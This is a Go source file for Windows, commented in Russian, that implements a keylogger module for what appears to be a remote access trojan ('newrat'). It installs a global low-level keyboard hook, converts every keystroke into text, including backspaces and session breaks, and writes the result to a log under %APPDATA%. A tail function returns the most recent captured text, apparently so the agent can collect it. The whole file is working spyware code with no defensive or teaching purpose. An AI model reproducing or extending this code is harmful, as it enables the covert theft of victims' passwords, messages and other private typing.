//go:build windows

package agent

// M4: кейлоггер (WH_KEYBOARD_LL) с логом в %APPDATA%\newrat\keys.log и стеммер.

import (
	"errors"
	"io"
	"os"
	"path/filepath"
	"sync"
	"syscall"
	"time"
	"unicode"
	"unsafe"
)

const (
	whKeyboardLL = 13
	wmKeyDown    = 0x100
	wmKeyUp      = 0x101
	wmSysKeyDown = 0x104
	wmSysKeyUp   = 0x105
	wmQuit       = 0x12

	keysMaxBytes = 2 << 20 // хвост лога ~2 МиБ, старше отрезается
)

// KBDLLHOOKSTRUCT
type kbdHook struct {
	VkCode      uint32
	ScanCode    uint32
	Flags       uint32
	Time        uint32
	DwExtraInfo uintptr
}

type keylogger struct {
	mu      sync.Mutex
	running bool
	path    string
	f       *os.File
	shift   bool
	caps    bool
	idle    time.Time
	hook    uintptr
	tid     uintptr
	lastVK  uint32
	lastRep time.Time
}

var keylog = &keylogger{}

// start — запуск хука; ошибка, если не поднялся.
func (k *keylogger) start() error {
	k.mu.Lock()
	defer k.mu.Unlock()
	if k.running {
		return nil
	}
	k.path = ""
	if dir, err := appDataDir(); err == nil {
		k.path = filepath.Join(dir, "keys.log")
	}
	if k.path != "" {
		if fi, err := os.Stat(k.path); err == nil && fi.Size() > keysMaxBytes {
			trimFront(k.path, keysMaxBytes/2)
		}
		f, err := os.OpenFile(k.path, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0600)
		if err == nil {
			k.f = f
		}
	}
	k.running = true
	ready := make(chan uintptr, 1)
	go func() {
		cb := syscall.NewCallback(func(code int, wparam uintptr, lparam uintptr) uintptr {
			if code >= 0 {
				p := unsafe.Pointer(lparam)
				keylog.event(uint32(wparam), (*kbdHook)(p))
			}
			r, _, _ := procCallNextHookEx.Call(0, uintptr(code), wparam, lparam)
			return r
		})
		// WH_KEYBOARD_LL не требует DLL, но поток с циклом сообщений обязателен
		k.hook, _, _ = procSetWindowsHookExW.Call(whKeyboardLL, cb, 0, 0)
		k.tid, _, _ = procGetCurrentThreadId.Call()
		ready <- k.hook
		msgLoop()
	}()
	select {
	case h := <-ready:
		if h == 0 {
			k.running = false
			if k.f != nil {
				_ = k.f.Close()
				k.f = nil
			}
			return errors.New("SetWindowsHookEx: не удалось поставить хук")
		}
	case <-time.After(3 * time.Second):
	}
	return nil
}

// msgLoop — GetMessage/TranslateMessage/DispatchMessage до WM_QUIT.
func msgLoop() {
	var msg [48]byte // MSG x64
	for {
		r, _, _ := procGetMessageW.Call(uintptr(unsafe.Pointer(&msg[0])), 0, 0, 0)
		if int32(r) <= 0 {
			return
		}
		user32.NewProc("TranslateMessage").Call(uintptr(unsafe.Pointer(&msg[0])))
		user32.NewProc("DispatchMessageW").Call(uintptr(unsafe.Pointer(&msg[0])))
	}
}

// stop — снять хук (поток хука заканчивается вместе с сообщением).
func (k *keylogger) stop() {
	k.mu.Lock()
	defer k.mu.Unlock()
	if !k.running {
		return
	}
	k.running = false
	if k.hook != 0 {
		procUnhookWindowsHookEx.Call(k.hook)
		k.hook = 0
	}
	if k.tid != 0 {
		procPostThreadMessageW.Call(k.tid, wmQuit, 0, 0)
		k.tid = 0
	}
	k.write("\n")
	if k.f != nil {
		_ = k.f.Close()
		k.f = nil
	}
}

// event — обработка нажатия; строки пишутся в лог.
func (k *keylogger) event(msg uint32, h *kbdHook) {
	if h == nil {
		return
	}
	k.mu.Lock()
	defer k.mu.Unlock()
	if !k.running {
		return
	}
	if msg == wmKeyUp || msg == wmSysKeyUp {
		if h.VkCode == vkShift {
			k.shift = false
		}
		return
	}
	k.lastVK, k.lastRep = h.VkCode, time.Now()
	now := time.Now()
	// разрыв сессии после 3 мин молчания
	if !k.idle.IsZero() && now.Sub(k.idle) > 3*time.Minute {
		k.write("\n[--] ")
	}
	k.idle = now

	switch h.VkCode {
	case vkShift, vkLShift:
		k.shift = true
		return
	case vkCaps:
		k.caps = !k.caps
		return
	case vkReturn:
		k.write("\n")
	case vkTab:
		k.write("\t")
	case vkSpace:
		k.write(" ")
	case vkBack:
		k.write("[<]")
	case vkEscape:
		k.write("[esc]")
	case vkLeft, vkRight, vkUp, vkDown:
		k.write("[←→↑↓]")
	case vkCtrl, vkLCtrl, vkAlt, vkLAlt, vkRAlt, vkWin, vkRCtrl:
		return
	default:
		if c := keyChar(h); c != "" {
			k.write(c)
		}
	}
}

const (
	vkBack   = 0x08
	vkTab    = 0x09
	vkReturn = 0x0D
	vkShift  = 0x10
	vkCtrl   = 0x11
	vkAlt    = 0x12
	vkCaps   = 0x14
	vkEscape = 0x1B
	vkSpace  = 0x20
	vkLeft   = 0x25
	vkUp     = 0x26
	vkRight  = 0x27
	vkDown   = 0x28
	vkWin    = 0x5B
	vkLShift = 0xA0
	vkRShift = 0xA1
	vkLCtrl  = 0xA2
	vkRCtrl  = 0xA3
	vkLAlt   = 0xA4
	vkRAlt   = 0xA5
)

// keyChar — печатный символ по VK; спецклавиши пустые.
func keyChar(h *kbdHook) string {
	layout, err := getKeyboardLayout(0)
	if err != nil {
		return ""
	}
	var buf [8]uint16
	shiftDown, _, _ := procGetKeyState.Call(vkShift)
	capsDown, _, _ := procGetKeyState.Call(vkCaps)
	var state [256]byte
	procGetKeyboardState.Call(uintptr(unsafe.Pointer(&state[0])))
	state[vkShift] = 0
	if shiftDown&0x8000 != 0 {
		state[vkShift] = 0x80
	}
	state[vkCaps] = 0
	if capsDown&1 != 0 {
		state[vkCaps] = 0x01
	}
	r, _, _ := procToUnicodeEx.Call(uintptr(h.VkCode), uintptr(h.ScanCode), uintptr(unsafe.Pointer(&state[0])),
		uintptr(unsafe.Pointer(&buf[0])), 8, 0, layout)
	if int32(r) <= 0 {
		return ""
	}
	s := syscall.UTF16ToString(buf[:int(r)])
	if len(s) == 1 {
		ru := []rune(s)[0]
		if unicode.IsPrint(ru) {
			return s
		}
	}
	return ""
}

func getKeyboardLayout(thread uintptr) (uintptr, error) {
	h, _, err := procGetKeyboardLayout.Call(thread)
	return h, err
}

// write — в лог; ошибки молча.
func (k *keylogger) write(s string) {
	if k.f == nil || s == "" {
		return
	}
	_, _ = k.f.WriteString(s)
}

// tail — последние n байт лога.
func (k *keylogger) tail(n int) (string, error) {
	path := k.path
	if path == "" {
		return "", os.ErrNotExist
	}
	raw, err := os.ReadFile(path)
	if err != nil {
		return "", err
	}
	if len(raw) > n {
		raw = raw[len(raw)-n:]
		for len(raw) > 0 && raw[0]&0xC0 == 0x80 {
			raw = raw[1:]
		}
	}
	return string(raw), nil
}

// trimFront — оставляет хвост keep байт (начало обрезается по границе руны).
func trimFront(path string, keep int64) {
	st, err := os.Stat(path)
	if err != nil || st.Size() <= keep {
		return
	}
	src, err := os.Open(path)
	if err != nil {
		return
	}
	defer src.Close()
	if _, err := src.Seek(-keep, 2); err != nil {
		return
	}
	raw, err := io.ReadAll(src)
	if err != nil {
		return
	}
	for len(raw) > 0 && raw[0]&0xC0 == 0x80 { // оборванная руна
		raw = raw[1:]
	}
	tmp := path + ".tmp"
	if err := os.WriteFile(tmp, raw, 0600); err != nil {
		return
	}
	_ = os.Rename(tmp, path)
}
